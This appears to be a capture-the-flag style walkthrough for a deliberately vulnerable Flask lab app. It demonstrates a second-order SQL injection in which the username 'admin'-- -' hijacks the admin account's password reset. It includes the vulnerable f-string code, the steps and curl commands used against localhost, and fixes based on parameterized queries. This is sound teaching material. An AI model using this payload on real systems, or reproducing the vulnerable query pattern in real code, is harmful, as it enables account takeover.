# Second Thoughts — Walkthrough

| | |
|---|---|
| **Vulnerability** | Second-order SQL injection |
| **App** | [`vuln-apps/second-thoughts/app/`](../app/) |
| **Stack** | Python, Flask, SQLite, Gunicorn, Docker |

## Running locally

```bash
cd vuln-apps/second-thoughts/app
docker build -t ivwa-second-thoughts .
docker run --rm -p 127.0.0.1:10006:10000 -e FLAG='IVWA{demo}' ivwa-second-thoughts
```

Open <http://localhost:10006>. Each browser session gets its own SQLite database under `/app/data`; clearing cookies starts a fresh copy.

## The vulnerability

Registration and login use parameterized queries, so the malicious value cannot change the SQL when it first arrives. It is stored safely. The bug appears later, when the password-change routine reads that stored username and interpolates it into a new SQL statement:

```python
stored = conn.execute(
    "SELECT username FROM users WHERE id = ?", (user["id"],)
).fetchone()

conn.execute(
    f"UPDATE users SET password_hash = '{new_hash}' "
    f"WHERE username = '{stored['username']}'"
)
```

The value entered at registration is only interpreted during the later update. That delayed execution is what makes this a **second-order** injection.

## Exploit steps

### 1. Register an account with a SQL payload as the username

On `/register`, create an account with:

```text
Username: admin'-- -
Password: firstpass
```

Registration uses a parameterized `INSERT`, so the quote is stored as ordinary text and the account is created normally.

### 2. Trigger the stored value through Account settings

After signing in, open **Account settings** and choose the **Security** section. Under **Update password**, set the password to:

```text
pwned123
```

The password-update code builds this statement:

```sql
UPDATE users SET password_hash = '...' WHERE username = 'admin'-- -'
```

`-- -` starts a SQL comment, so the trailing quote is ignored. The update targets the real `admin` account instead of the account that was just registered, and sets the admin password to `pwned123`.

### 3. Sign in as the administrator

Sign out, then log in with:

```text
Username: admin
Password: pwned123
```

The administrator console appears on the dashboard and displays the flag.

The same flow can be reproduced with curl:

```bash
curl -c cookies -b cookies \
  --data-urlencode "username=admin'-- -" \
  --data-urlencode "password=firstpass" \
  http://localhost:10006/register

curl -b cookies -c cookies \
  --data-urlencode "password=pwned123" \
  http://localhost:10006/settings/security/password

curl -L -c cookies -b cookies \
  --data-urlencode "username=admin" \
  --data-urlencode "password=pwned123" \
  http://localhost:10006/login
```

## Root cause

The developer correctly parameterized the queries on the way in, but assumed stored data was now trusted forever. It is not. Any value that is later placed into a SQL string with an f-string can become code again, even if it was harmless when inserted.

The update also identifies the target row by a mutable, user-chosen field (`username`) instead of the immutable primary key.

## How to fix it

Keep using placeholders at every SQL call site, including queries built from previously stored data. Update by primary key so the username never needs to be interpolated at all:

```python
conn.execute(
    "UPDATE users SET password_hash = ? WHERE id = ?",
    (new_hash, user["id"]),
)
```

If the username must be used, it is still a bound parameter:

```python
conn.execute(
    "UPDATE users SET password_hash = ? WHERE username = ?",
    (new_hash, stored["username"]),
)
```

Additional hardening:

- Never build SQL with f-strings, `%` formatting, `.format()`, or string concatenation, regardless of where the data came from.
- Prefer updating by an immutable primary key; do not let users choose arbitrary usernames if a fixed identifier would do.
- Re-authenticate or require the current password before changing a password, and invalidate other sessions afterward.
- Validate usernames against a strict allowlist pattern as defense in depth, not as the primary fix.
- Add regression tests that register quote/comment characters and then exercise every later query that touches the stored value.

## Design notes

- Registration and login are parameterized, so `admin'-- -` cannot bypass authentication directly.
- The staff table is rendered with Jinja autoescaping, so the stored username is not an XSS vector.
- Each new lab database contains an administrator password generated randomly and discarded. The intended way in is the second-order injection.
- Seven seeded staff accounts populate the directory for realism; their passwords are random and discarded.
- The flag is written to `/flag.txt` from the `FLAG` environment variable at container start and is not part of the image or this repository.
- Documentation sits outside `app/`, so the Docker build context does not include this walkthrough.
